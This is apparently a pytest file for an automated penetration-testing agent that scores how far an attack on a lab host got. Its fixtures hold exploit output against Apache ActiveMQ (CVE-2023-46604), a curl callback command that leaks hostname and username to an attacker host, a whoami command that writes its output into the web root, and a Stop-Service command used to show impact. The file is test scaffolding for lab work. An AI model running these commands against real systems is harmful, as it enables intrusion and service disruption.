        VulnerabilityHypothesis(
            id="H-protocol",
            target="192.168.78.130",
            service="amqp",
            title="Protocol path should be validated with a custom probe",
            status="hypothesis",
        )
    )
    text = "python probe.py 192.168.78.130 5672\nProtocol handshake attempted; authentication failed\n"
    findings = parse_tool_output("kali_bash_exec", text, "")

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="kali_bash_exec",
            command=("kali-bash", "exec"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert any(item.get("type") == "validation_result" for item in findings)
    assert state.summary.l3_validation is False
    assert state.summary.l4_control is False


def test_kali_bash_protocol_probe_extracts_tcp_service_from_target_line() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )
    state.hypotheses.append(
        VulnerabilityHypothesis(
            id="H-protocol",
            target="192.168.78.130",
            service="tcp:61616",
            title="Custom protocol probe",
            status="hypothesis",
        )
    )
    text = """
[*] Target: 192.168.78.130:61616
[+] WFI handshake OK
[+] Exploit packet sent (108 bytes)
[+] No response - exploit likely triggered
"""
    findings = parse_tool_output("kali_bash_exec", text, "")

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="kali_bash_exec",
            command=("kali-bash", "exec"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    validation = next(item for item in findings if item.get("type") == "validation_result")
    assert validation["service"] == "tcp:61616"
    assert validation["status"] == "attempted"
    assert state.summary.l3_validation is False
    assert state.summary.l4_control is False


def test_kali_bash_missing_local_tool_does_not_mark_l3_validation() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )
    state.hypotheses.append(
        VulnerabilityHypothesis(
            id="H-mqtt",
            target="192.168.78.130",
            service="mqtt",
            title="MQTT anonymous access might be exploitable",
            status="hypothesis",
        )
    )
    text = "timeout: failed to run command \u2018mosquitto_sub\u2019: No such file or directory\nMQTT anonymous sub failed\n"
    findings = parse_tool_output("kali_bash_exec", text, "")

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="kali_bash_exec",
            command=("kali-bash", "exec"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert any(item.get("type") == "tool_dependency_missing" for item in findings)
    assert not any(item.get("type") == "validation_result" for item in findings)
    assert state.summary.l3_validation is False
    assert state.hypotheses[0].status == "hypothesis"


def test_kali_bash_status_selected_job_listener_exit_adds_next_action() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )
    text = """
{
  "type": "kali_bash_status",
  "selected_job": {
    "job_id": "srv-1782742062569",
    "pid": 999999,
    "alive": false,
    "log_path": "/tmp/srv.log",
    "log_tail": "[+] OOB callback listener active on port 8083\\nOOB listener started\\n"
  },
  "job_log_excerpt": "[+] OOB callback listener active on port 8083\\nOOB listener started\\n"
}
"""
    findings = parse_tool_output("kali_bash_status", text, "")

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="kali_bash_status",
            command=("kali-bash", "status"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    listener = next(item for item in findings if item.get("type") == "kali_bash_listener_state")
    assert listener["status"] == "listener_exited"
    assert listener["alive"] is False
    assert any("restart it as a managed background job" in action for action in state.next_actions)


def test_kali_bash_command_proof_marks_command_primitive_without_l4_or_l5() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )
    text = """
Listening on 0.0.0.0:8000
GET /proof from 192.168.78.130
200 OK
"""
    findings = parse_tool_output("kali_bash_status", text, "")

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="kali_bash_status",
            command=("kali-bash", "status"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert any(item.get("type") == "target_command_result" for item in findings)
    assert state.summary.command_primitive is True
    assert state.summary.l4_control is False
    assert state.summary.l5_impact is False


def test_kali_bash_oob_command_primitive_is_not_l4_control() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )
    text = """
[+] Serving XML: http://192.168.78.129:8000/poc.xml
[+] Trigger sent; waiting 35s for XML fetch/proof callback...
[http] 192.168.78.130 GET /poc.xml
[http] 192.168.78.130 GET /poc.xml
[http] 192.168.78.130 GET /l4-WIN-TARGET-01-SYSTEM
"""
    findings = parse_tool_output("kali_bash_exec", text, "")

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="kali_bash_exec",
            command=("kali-bash", "exec", "amq-oob"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    proof = next(item for item in findings if item.get("type") == "target_command_result")
    assert proof["command_evidence"]["source_ip"] == "192.168.78.130"
    assert proof["command_evidence"]["path"] == "/l4-WIN-TARGET-01-SYSTEM"
    assert state.summary.command_primitive is True
    assert state.summary.l4_control is False
    assert state.summary.l5_impact is False


def test_activemq_openwire_probe_manual_baseline_marks_command_primitive_not_l4() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )
    text = """
[+] Serving XML: http://192.168.78.129:8000/poc.xml
[+] Command: C:\\Windows\\System32\\curl.exe http://192.168.78.129:8000/l4-%COMPUTERNAME%-%USERNAME%
[+] Trigger sent; waiting 35s for XML fetch/proof callback...
[http] 192.168.78.130 GET /poc.xml
[http] 192.168.78.130 GET /poc.xml
[http] 192.168.78.130 GET /l4-WIN-TARGET-01-SYSTEM
NETSEC_ACTIVEMQ_PROBE_JSON {"type":"activemq_openwire_command_probe","target":"192.168.78.130","rport":61616,"status":"success"}
"""
    findings = attach_request_context(
        parse_tool_output("activemq_openwire_command_probe", text, ""),
        tool_id="activemq_openwire_command_probe",
        arguments={"rhost": "192.168.78.130", "rport": 61616},
    )

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="activemq_openwire_command_probe",
            command=("python3", "/tmp/amq46604_oob.py"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    proof = next(item for item in findings if item.get("type") == "target_command_result" and item.get("control_evidence"))
    assert proof["source"] == "activemq_openwire_command_probe"
    assert proof["command_evidence"]["source_ip"] == "192.168.78.130"
    assert proof["command_evidence"]["path"] == "/l4-WIN-TARGET-01-SYSTEM"
    assert state.summary.command_primitive is True
    assert state.summary.l4_control is False
    assert state.summary.l5_impact is False


def test_activemq_openwire_probe_xml_fetch_only_is_not_command_primitive() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )
    text = """
[+] Serving XML: http://192.168.78.129:8000/poc.xml
[http] 192.168.78.130 GET /poc.xml
[http] 192.168.78.130 GET /poc.xml
NETSEC_ACTIVEMQ_PROBE_JSON {"type":"activemq_openwire_command_probe","target":"192.168.78.130","rport":61616,"status":"success"}
"""
    findings = attach_request_context(
        parse_tool_output("activemq_openwire_command_probe", text, ""),
        tool_id="activemq_openwire_command_probe",
        arguments={"rhost": "192.168.78.130", "rport": 61616},
    )

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="activemq_openwire_command_probe",
            command=("python3", "/tmp/amq46604_oob.py"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert any(item.get("type") == "http_request_observed" for item in findings)
    assert not any(item.get("type") == "target_command_result" and item.get("control_evidence") for item in findings)
    assert state.summary.command_primitive is False
    assert state.summary.l4_control is False


def test_activemq_openwire_probe_before_after_ports_marks_l5_without_l4() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="impact_validation",
    )
    state.services.append(
        ServiceFinding(
            host="192.168.78.130",
            port=61616,
            protocol="tcp",
            state="open",
            service="apachemq",
        )
    )
    text = """
[+] Serving XML: http://192.168.78.129:8000/poc.xml
[http] 192.168.78.130 GET /poc.xml
[http] 192.168.78.130 GET /l4-WIN-TARGET-01-SYSTEM
NETSEC_ACTIVEMQ_PROBE_JSON {"type":"activemq_openwire_command_probe","target":"192.168.78.130","rport":61616,"status":"success","before":[{"host":"192.168.78.130","port":61616,"protocol":"tcp","state":"open","service":"apachemq"}],"after":[{"host":"192.168.78.130","port":61616,"protocol":"tcp","state":"closed","service":"apachemq"}]}
"""
    findings = attach_request_context(
        parse_tool_output("activemq_openwire_command_probe", text, ""),
        tool_id="activemq_openwire_command_probe",
        arguments={"rhost": "192.168.78.130", "rport": 61616},
    )

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="activemq_openwire_command_probe",
            command=("python3", "/tmp/amq46604_oob.py", "--cmd", "Stop-Service ActiveMQ"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert any(item.get("type") == "target_command_result" and item.get("impact_observed") for item in findings)
    assert state.summary.command_primitive is True
    assert state.summary.l4_control is False
    assert state.summary.l5_impact is True
    assert state.summary.impact_without_session is True


def test_kali_bash_command_proof_from_non_target_does_not_mark_l4() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )
    text = """
Listening on 0.0.0.0:8000
192.168.78.129 - - [29/Jun/2026 07:35:12] "GET /proof HTTP/1.1" 200 -
"""
    findings = parse_tool_output("kali_bash_status", text, "")

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="kali_bash_status",
            command=("kali-bash", "status"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert any(item.get("type") == "target_command_result" for item in findings)
    assert state.summary.l3_validation is True
    assert state.summary.l4_control is False
    assert any("Ignored non-target control proof" in note for note in state.summary.notes)


def test_kali_bash_payload_fetch_is_not_l4_command_proof() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )
    text = """
Serving HTTP on 0.0.0.0 port 9091
192.168.78.130 - - [29/Jun/2026 07:35:12] "GET /exploit.xml HTTP/1.1" 200 -
"""
    findings = parse_tool_output("kali_bash_status", text, "")

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="kali_bash_status",
            command=("kali-bash", "status"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert any(item.get("type") == "http_request_observed" for item in findings)
    assert not any(item.get("type") == "target_command_result" for item in findings)
    assert state.summary.l4_control is False


def test_kali_bash_callback_timeout_text_is_not_l4_command_proof() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )
    text = """
[*] Target: 192.168.78.130:61616
[*] Command: whoami
[*] Callback: http://192.168.78.129:9998
[*] Sending exploit packet (761 bytes)...
[*] Packet sent, waiting for callback...
[-] No callback received within timeout
"""
    findings = parse_tool_output("kali_bash_exec", text, "")

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="kali_bash_exec",
            command=("kali-bash", "exec", "default"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert not any(item.get("type") == "target_command_result" for item in findings)
    assert state.summary.l4_control is False


def test_kali_bash_callback_received_from_target_marks_command_primitive_not_l4() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )
    text = """
[+] CALLBACK RECEIVED from 192.168.78.130: GET /proof-whoami-WIN-TARGET.txt
"""
    findings = parse_tool_output("kali_bash_exec", text, "")

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="kali_bash_exec",
            command=("kali-bash", "exec", "default"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert any(item.get("type") == "target_command_result" for item in findings)
    assert state.summary.command_primitive is True
    assert state.summary.l4_control is False
    assert state.summary.l5_impact is False


def test_kali_bash_python_server_target_proof_marks_command_primitive() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )
    text = """
Serving HTTP on 0.0.0.0 port 9999
192.168.78.130 - - [29/Jun/2026 07:35:12] "GET /pwned.txt HTTP/1.1" 200 -
"""
    findings = parse_tool_output("kali_bash_status", text, "")

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="kali_bash_status",
            command=("kali-bash", "status"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert any(item.get("type") == "target_command_result" for item in findings)
    assert state.summary.command_primitive is True
    assert state.summary.l4_control is False
    assert state.summary.l5_impact is False


def test_curl_target_proof_response_marks_l4_only_for_selected_target() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )
    finding = {
        "type": "target_command_result",
        "source": "curl_http_probe",
        "service": "http",
        "status": "command_executed",
        "credential_valid": True,
        "control_evidence": True,
        "host": "192.168.78.130",
        "url": "http://192.168.78.130/proof.txt",
        "command_evidence": {
            "execution_marker": "http_proof_response_seen",
            "raw_excerpt": "PWNED proof",
        },
    }

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="curl_http_probe",
            command=("curl", "http://192.168.78.130/proof.txt"),
            status="success",
            returncode=0,
            stdout="HTTP/1.1 200 OK\n\nPWNED proof",
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=(finding,),
            summary="PWNED proof",
        ),
    )

    assert state.summary.l4_control is True


def test_target_readable_proof_file_completes_cross_service_control_attempt() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )
    state.control_proof_attempts.append(
        ControlProofAttempt(
            id="control-proof-activemq",
            target="192.168.78.130",
            service="tcp:61616",
            module="exploit/multi/misc/example",
            status="active",
            created_step=10,
            updated_step=10,
        )
    )
    finding = {
        "type": "target_command_result",
        "source": "curl_http_probe",
        "service": "http",
        "status": "command_executed",
        "credential_valid": True,
        "control_evidence": True,
        "host": "192.168.78.130",
        "url": "http://192.168.78.130/proof.txt",
        "command_evidence": {
            "execution_marker": "http_proof_response_seen",
            "raw_excerpt": "WIN-TARGET-01",
        },
    }

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="curl_http_probe",
            command=("curl", "http://192.168.78.130/proof.txt"),
            status="success",
            returncode=0,
            stdout="HTTP/1.1 200 OK\n\nWIN-TARGET-01",
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=(finding,),
            summary="WIN-TARGET-01",
        ),
    )

    assert state.summary.l4_control is True
    assert state.control_proof_attempts[0].status == "proved"


def test_curl_non_target_proof_response_does_not_mark_l4() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )
    finding = {
        "type": "target_command_result",
        "source": "curl_http_probe",
        "service": "http",
        "status": "command_executed",
        "credential_valid": True,
        "control_evidence": True,
        "host": "192.168.78.129",
        "url": "http://192.168.78.129:9999/proof.txt",
        "command_evidence": {
            "execution_marker": "http_proof_response_seen",
            "raw_excerpt": "PWNED proof",
        },
    }

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="curl_http_probe",
            command=("curl", "http://192.168.78.129:9999/proof.txt"),
            status="success",
            returncode=0,
            stdout="HTTP/1.1 200 OK\n\nPWNED proof",
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=(finding,),
            summary="PWNED proof",
        ),
    )

    assert state.summary.l3_validation is True
    assert state.summary.l4_control is False
    assert any("Ignored non-target HTTP proof" in note for note in state.summary.notes)


def test_repeated_negative_proof_feedback_blocks_pending_attempt_without_l4() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )
    state.control_proof_attempts.append(
        ControlProofAttempt(
            id="control-proof-activemq",
            target="192.168.78.130",
            service="tcp:61616",
            module="exploit/multi/misc/example",
            status="active",
            created_step=10,
            updated_step=10,
        )
    )

    for index in range(3):
        observe_tool_output(
            state,
            ToolOutput(
                tool_id="target_shell_command",
                command=("curl", "http://192.168.78.130:8161/api"),
                status="success",
                returncode=0,
                stdout='{"error":"java.lang.Exception : No access from client 192.168.78.129 allowed","status":403}',
                stderr="",
                started_at="start",
                ended_at="end",
                parsed_findings=(
                    {
                        "type": "target_command_result",
                        "source": "target_shell_command",
                        "service": "tcp:61616",
                        "status": "unknown",
                        "credential_valid": False,
                        "control_evidence": False,
                        "impact_observed": False,
                        "command_evidence": {},
                        "raw": f'{{"status":403,"attempt":{index}}}',
                    },
                ),
                summary="403 no access",
            ),
        )

    assert state.summary.l4_control is False
    assert state.control_proof_attempts[0].status == "blocked"
    assert "repeated negative proof evidence" in state.control_proof_attempts[0].failure_reason


def test_curl_target_proof_response_with_impact_marks_l4_and_l5() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )
    stdout = "HTTP/1.1 200 OK\r\nContent-Length: 30\r\n\r\nPWNED proof service stopped\n"
    findings = parse_tool_output("curl_http_probe", stdout, "")
    for finding in findings:
        finding.setdefault("host", "192.168.78.130")
        finding.setdefault("url", "http://192.168.78.130/proof.txt")

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="curl_http_probe",
            command=("curl", "http://192.168.78.130/proof.txt"),
            status="success",
            returncode=0,
            stdout=stdout,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary="PWNED proof service stopped",
        ),
    )

    assert any(item.get("type") == "target_command_result" and item.get("impact_observed") for item in findings)
    assert state.summary.command_primitive is True
    assert state.summary.l4_control is True
    assert state.summary.l5_impact is True


def test_curl_plain_baseline_page_does_not_mark_l4_control() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )
    stdout = (
        "HTTP/1.1 200 OK\r\n"
        "Server: Microsoft-IIS/10.0\r\n"
        "Content-Length: 33\r\n"
        "\r\n"
        "WIN-TARGET-01 IIS baseline page"
    )
    findings = parse_tool_output("curl_http_probe", stdout, "")
    findings = [
        dict(item, host="192.168.78.130", url="http://192.168.78.130/", path="/")
        for item in findings
    ]

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="curl_http_probe",
            command=("curl", "-i", "http://192.168.78.130/"),
            status="success",
            returncode=0,
            stdout=stdout,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=stdout,
            request_arguments={"url": "http://192.168.78.130/"},
        ),
    )

    assert not any(item.get("type") == "target_command_result" for item in findings)
    assert state.summary.l4_control is False


def test_curl_authenticated_admin_html_does_not_mark_l4_control() -> None:
    stdout = (
        "HTTP/1.1 200 OK\r\n"
        "Content-Type: text/html;charset=utf-8\r\n"
        "\r\n"
        "<html><head><title>localhost : ActiveMQ Console</title></head><body>Queues</body></html>"
    )
    findings = parse_tool_output("curl_http_probe", stdout, "")

    assert any(item.get("type") == "http_response" for item in findings)
    assert not any(item.get("type") == "target_command_result" for item in findings)


def test_target_shell_before_after_state_change_marks_l5_impact() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="impact_validation",
    )
    text = """
=== BEFORE ===
<queue name="cmd.test">
  <stats size="0" consumerCount="1" enqueueCount="1" dequeueCount="1"/>
</queue>
=== ATTEMPT REST POST ===
Message sent
=== AFTER ===
<queue name="cmd.test">
  <stats size="1" consumerCount="1" enqueueCount="2" dequeueCount="1"/>
</queue>
"""
    findings = parse_tool_output("target_shell_command", text, "")

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="target_shell_command",
            command=("sh", "-lc", "curl before-after"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    target_result = next(item for item in findings if item.get("type") == "target_command_result")
    assert target_result["status"] == "target_state_changed"
    assert target_result["impact_observed"] is True
    assert any(item.get("name") == "size" and item.get("before") == 0 and item.get("after") == 1 for item in target_result["state_changes"])
    assert state.summary.command_primitive is True
    assert state.summary.l4_control is False
    assert state.summary.l5_impact is True


def test_python_probe_runner_callback_from_target_marks_command_primitive_not_l4() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )
    text = """
[+] Starting HTTP server thread...
[HTTP] GET /proof-whoami.txt from 192.168.78.130
[+] HTTP callback received! Exploit likely succeeded.
"""
    findings = parse_tool_output("python_probe_runner", text, "")

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="python_probe_runner",
            command=("python3", "probe.py"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert any(item.get("type") == "target_command_result" and item.get("control_evidence") for item in findings)
    assert state.summary.command_primitive is True
    assert state.summary.l4_control is False


def test_python_probe_runner_without_callback_does_not_mark_l4_control() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )
    text = """
[+] Payload sent!
[-] No HTTP callback within timeout.
"""
    findings = parse_tool_output("python_probe_runner", text, "")

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="python_probe_runner",
            command=("python3", "probe.py"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert not any(item.get("type") == "target_command_result" and item.get("control_evidence") for item in findings)
    assert state.summary.l4_control is False


def test_target_shell_command_service_state_regression_marks_l5_impact() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )
    state.services.append(
        ServiceFinding(
            host="192.168.78.130",
            port=61616,
            protocol="tcp",
            state="open",
            service="apachemq",
            product="",
            version="",
            source="fixture",
        )
    )
    state.summary.l4_control = True
    text = """
Starting Nmap 7.98
Nmap scan report for 192.168.78.130
PORT      STATE  SERVICE
61616/tcp closed apachemq
"""
    findings = parse_tool_output("target_shell_command", text, "")

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="target_shell_command",
            command=("nmap", "-p", "61616", "192.168.78.130"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert state.summary.l5_impact is True


def test_service_state_regression_can_mark_l5_without_l4_session_after_command_primitive() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )
    state.services.append(
        ServiceFinding(
            host="192.168.78.130",
            port=61616,
            protocol="tcp",
            state="open",
            service="apachemq",
            product="",
            version="",
            source="fixture",
        )
    )
    state.summary.command_primitive = True
    text = """
Starting Nmap 7.98
Nmap scan report for 192.168.78.130
PORT      STATE  SERVICE
61616/tcp closed apachemq
"""
    findings = parse_tool_output("target_shell_command", text, "")

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="target_shell_command",
            command=("nmap", "-p", "61616", "192.168.78.130"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert state.summary.command_primitive is True
    assert state.summary.l4_control is False
    assert state.summary.l5_impact is True
    assert state.summary.impact_without_session is True


def test_metasploit_no_session_adds_command_proof_guidance() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )
    state.hypotheses.append(
        VulnerabilityHypothesis(
            id="H-activemq",
            target="192.168.78.130",
            service="activemq",
            title="ActiveMQ control path exists",
            severity="high",
            status="validation_evidence_seen",
        )
    )
    text = "Exploit completed, but no session was created.\n[*] Metasploit local handler/server stopped (tool lifecycle; not target impact evidence by itself)."
    findings = parse_metasploit_exploit(text)

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="metasploit_exploit",
            command=("msfconsole", "-x", "run"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert any(
        "remote command output" in item.lower() or "target-readable proof file" in item.lower()
        for item in state.next_actions
    )
    assert any("handler lifecycle" in item.lower() for item in state.summary.notes)


def test_metasploit_generic_command_payload_is_proof_pending_not_l4() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )
    text = (
        "PAYLOAD => cmd/windows/generic\n"
        r"CMD => cmd.exe /c whoami > C:\inetpub\wwwroot\pwn.txt"
        "\n[*] Using URL: http://192.168.78.129:8080/AbCd\n"
        "[*] Sent ClassPathXmlApplicationContext configuration file.\n"
        "[*] Exploit completed, but no session was created.\n"
    )
    findings = parse_metasploit_exploit(text)

    assert findings[0]["type"] == "metasploit_command_proof_pending"
    assert findings[0]["status"] == "proof_pending"
    assert findings[0]["control_evidence"] is False
    assert r"C:\inetpub\wwwroot\pwn.txt" in findings[0]["command"]

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="metasploit_exploit",
            command=("msfconsole", "-x", "run"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert state.summary.l3_validation is True
    assert state.summary.l4_control is False


def test_metasploit_option_validation_error_is_repair_feedback() -> None:
    text = (
        "RHOSTS => 192.168.78.130\n"
        "RPORT => 61616\n"
        "PAYLOAD => cmd/windows/generic\n"
        "[-] 192.168.78.130:61616 - Msf::OptionValidateError One or more options failed to validate: CMD.\n"
    )

    findings = parse_metasploit_exploit(text)
    feedback = next(item for item in findings if item.get("type") == "tool_exec_failure_feedback")

    assert feedback["status"] == "invalid_arguments"
    assert feedback["failure_class"] == "invalid_arguments"
    assert "CMD" in feedback["summary"]
    assert any("cmd/generic" in item.lower() for item in feedback["repair_guidance"])


def test_metasploit_option_validation_error_does_not_consume_attack_path_retry() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )
    state.attack_paths.append(
        AttackPathRecord(
            id="exploit-framework:192.168.78.130:tcp:61616",
            family="exploit_framework",
            target="192.168.78.130",
            service="tcp:61616",
            status="active",
            attempts=2,
            no_progress_attempts=1,
            retry_budget=5,
            remaining_retry_budget=4,
        )
    )
    text = (
        "RHOSTS => 192.168.78.130\n"
        "RPORT => 61616\n"
        "PAYLOAD => cmd/windows/generic\n"
        "[-] 192.168.78.130:61616 - Msf::OptionValidateError One or more options failed to validate: CMD.\n"
    )

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="metasploit_exploit",
            command=("msfconsole", "-x", "run"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(parse_metasploit_exploit(text)),
            summary=text,
            request_arguments={
                "module": "exploit/multi/misc/apache_activemq_rce_cve_2023_46604",
                "target": "192.168.78.130",
                "rport": 61616,
                "payload": "cmd/windows/generic",
            },
        ),
    )

    record = state.attack_paths[0]
    assert record.status == "active"
    assert record.attempts == 2
    assert record.no_progress_attempts == 1
    assert record.remaining_retry_budget == 4
    assert "invalid_arguments" in record.failure_reasons


